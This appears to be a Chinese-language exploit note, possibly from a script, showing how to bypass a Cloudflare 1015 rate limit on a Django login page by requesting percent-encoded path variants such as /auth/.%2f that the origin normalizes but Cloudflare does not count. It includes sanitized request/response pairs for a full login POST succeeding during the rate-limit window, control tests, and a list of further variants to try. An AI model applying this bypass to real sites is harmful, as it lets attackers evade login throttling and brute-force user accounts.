# 根因
#  Cloudflare 1015 规则匹配的是「客户端发来的原始 URI 字面量」。
#  源站 nginx/Django 在路由前会做归一化：
#     %2f -> /        （百分号编码斜杠）
#     /./ -> /        （点段消解）
#  于是：
#     GET  /auth/     -> CF 规则命中 -> 429 (Error 1015)
#     GET  /auth/.%2f -> CF 规则不命中 -> 回源 -> nginx 归一化为 /auth/ -> 200 真登录页
#     POST /auth/.%2f -> 同上，直接落到登录视图，CF 完全不计数
#  注意：/auth/./ （未编码）会被 CF 自己规范化，仍 429；必须编码成 %2f。

# ---- 实测报文（脱敏） ----
# 1) 触发限流
GET /auth/ HTTP/2
Host: <TARGET>
User-Agent: <UA>
->
HTTP/2 429
retry-after: 10
content-length: 8571
<body> Access denied | <TARGET> used Cloudflare to restrict access ... Error 1015 </body>

# 2) 变体拿到真实登录页（紧接 429 之后，同一出口）
GET /auth/.%2f HTTP/2
Host: <TARGET>
->
HTTP/2 200
content-length: 10928
<body> ... name="csrfmiddlewaretoken" value="..." ... name="captcha_nonce" value="..." ... </body>

# 3) 变体上的完整登录（字面量路径仍在 429 窗口内）
POST /auth/.%2f HTTP/2
Host: <TARGET>
Origin: https://<TARGET>
Referer: https://<TARGET>/auth/
Content-Type: application/x-www-form-urlencoded

csrfmiddlewaretoken=<csrf>&login=<USER>&password=<PWD>&captcha=<ANSWER>&captcha_nonce=<NONCE>&cf-turnstile-response=<TOKEN>
->
HTTP/2 302
location: /profile/

# 4) 回归对照
GET /auth/ HTTP/2  -> 429, retry-after: 8

# 5) 负向对照（必须做）
GET /auth/./ HTTP/2 -> 429    # CF 规范化了点段
# 其它可试变体（按源站归一化习惯）：
#   /auth/%2e%2f   /auth/.%2E%2f   /auth/..%2f%2e/auth/   /auth//   /auth/%2e/
PY